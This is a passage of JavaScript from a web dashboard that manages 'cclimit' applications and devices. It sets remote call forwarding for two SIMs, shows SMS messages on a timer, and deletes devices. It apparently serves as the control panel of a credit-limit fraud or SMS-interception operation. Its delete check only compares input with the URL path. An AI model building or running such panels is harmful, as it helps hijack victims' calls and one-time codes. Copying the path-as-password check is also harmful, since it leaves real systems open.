        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify(payload)
    })
    .then(res => res.json())
    .then(resp => {
        if (resp.success) {
            currentDevice.sim1_forwarding_status = payload.sim1_status ? 'active' : 'inactive';
            currentDevice.sim1_forwarded_to      = payload.sim1_to;
            currentDevice.sim2_forwarding_status = payload.sim2_status ? 'active' : 'inactive';
            currentDevice.sim2_forwarded_to      = payload.sim2_to;

            closeModal('callSettingsModal');
            showToast('Call settings saved!', 'success');
        } else {
            showToast('Failed to save settings', 'danger');
        }
    });
}

function openDeleteModal(id) {
    deleteTargetId = id;
    const pwdInput = document.getElementById('deletePassword');
    if (pwdInput) pwdInput.value = '';
    openModal('deleteConfirmModal');
}

function confirmDelete(event) {
    event.preventDefault();
    if (!deleteTargetId) return;

    const entered = document.getElementById('deletePassword').value.trim();
    const pathParts = window.location.pathname.split('/').filter(Boolean);
    const folderPassword = pathParts.length > 0 ? pathParts[0] : '';

    if (entered !== folderPassword) {
        showToast('Incorrect password', 'danger');
        return;
    }

    fetch('/cclimit1/api/delete_cclimit_applications.php', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ id: deleteTargetId })
    })
    .then(res => res.json())
    .then(resp => {
        if (resp.success) {
            allApplications = allApplications.filter(a => a.id !== deleteTargetId);
            restoreFilters(); // Re-apply filters after deletion
            
            closeModal('deleteConfirmModal');
            deleteTargetId = null;
            showToast('Device deleted successfully', 'success');
        } else {
            showToast('Failed to delete', 'danger');
        }
    })
    .catch(() => {
        showToast('Failed to delete', 'danger');
    });
}

function openModal(modalId) {
    document.getElementById(modalId).classList.add('active');
}

function closeModal(modalId) {
    document.getElementById(modalId).classList.remove('active');

    if (modalId === 'smsModal') {
        clearInterval(smsInterval);
        smsInterval = null;
    }
}

// ============== UTILITY FUNCTIONS ==============
function showToast(message, type = 'success') {
    const bgColor = type === 'success' ? 'var(--success-color)' : type === 'danger' ? 'var(--danger-color)' : 'var(--accent-color)';
    const toast = document.createElement('div');
    toast.innerHTML = `<i class="fas fa-check-circle"></i> ${message}`;
    toast.style.cssText = `
        position: fixed;
        top: 20px;
        left: 50%;
        transform: translateX(-50%);
        background: ${bgColor};
        color: white;
        padding: 12px 24px;
        border-radius: 8px;
        z-index: 10000;
        display: flex;
        align-items: center;
        gap: 8px;
        box-shadow: var(--shadow-lg);
        animation: fadeIn 0.3s ease-out;
    `;
    document.body.appendChild(toast);
    setTimeout(() => {
        toast.style.animation = 'fadeOut 0.3s ease-out';
        setTimeout(() => toast.remove(), 300);
    }, 2000);
}

function isAnyModalOpen() {
    return document.querySelector('.modal-overlay.active') !== null;
}

// ============== EVENT LISTENERS ==============
document.getElementById('sim1Toggle').addEventListener('change', function () {
    document.getElementById('sim1Forward').disabled = !this.checked;
});

document.getElementById('sim2Toggle').addEventListener('change', function () {
    document.getElementById('sim2Forward').disabled = !this.checked;
});

document.addEventListener('click', function (e) {
    const el = e.target.closest('.copyable');
    if (!el) return;

    const text = el.getAttribute('data-copy');
    if (!text) return;

    navigator.clipboard.writeText(text).then(() => {
        showToast('Copied', 'success');
    });
});

document.querySelectorAll('.modal-overlay').forEach(overlay => {
    overlay.addEventListener('click', (e) => {
        if (e.target === overlay) {
            overlay.classList.remove('active');
        }
    });
});

// ============== AUTO REFRESH ==============
pageInterval = setInterval(() => {
    if (!isAnyModalOpen()) {
        loadApplications();
    }
}, 5000);

// ============== INITIALIZE ==============
loadApplications();
</script>
 <script>(function(){function c(){var b=a.contentDocument||a.contentWindow.document;if(b){var d=b.createElement('script');d.innerHTML="window.__CF$cv$params={r:'9a9a3e2500ce91ac',t:'MTc2NTAwNzk1NS4wMDAwMDA='};var a=document.createElement('script');a.nonce='';a.src='/cdn-cgi/challenge-platform/scripts/jsd/main.js';document.getElementsByTagName('head')[0].appendChild(a);";b.getElementsByTagName('head')[0].appendChild(d)}}if(document.body){var a=document.createElement('iframe');a.height=1;a.width=1;a.style.position='absolute';a.style.top=0;a.style.left=0;a.style.border='none';a.style.visibility='hidden';document.body.appendChild(a);if('loading'!==document.readyState)c();else if(window.addEventListener)document.addEventListener('DOMContentLoaded',c);else{var e=document.onreadystatechange||function(){};document.onreadystatechange=function(b){e(b);'loading'!==document.readyState&&(document.onreadystatechange=e,c())}}}})();</script></body>
</html>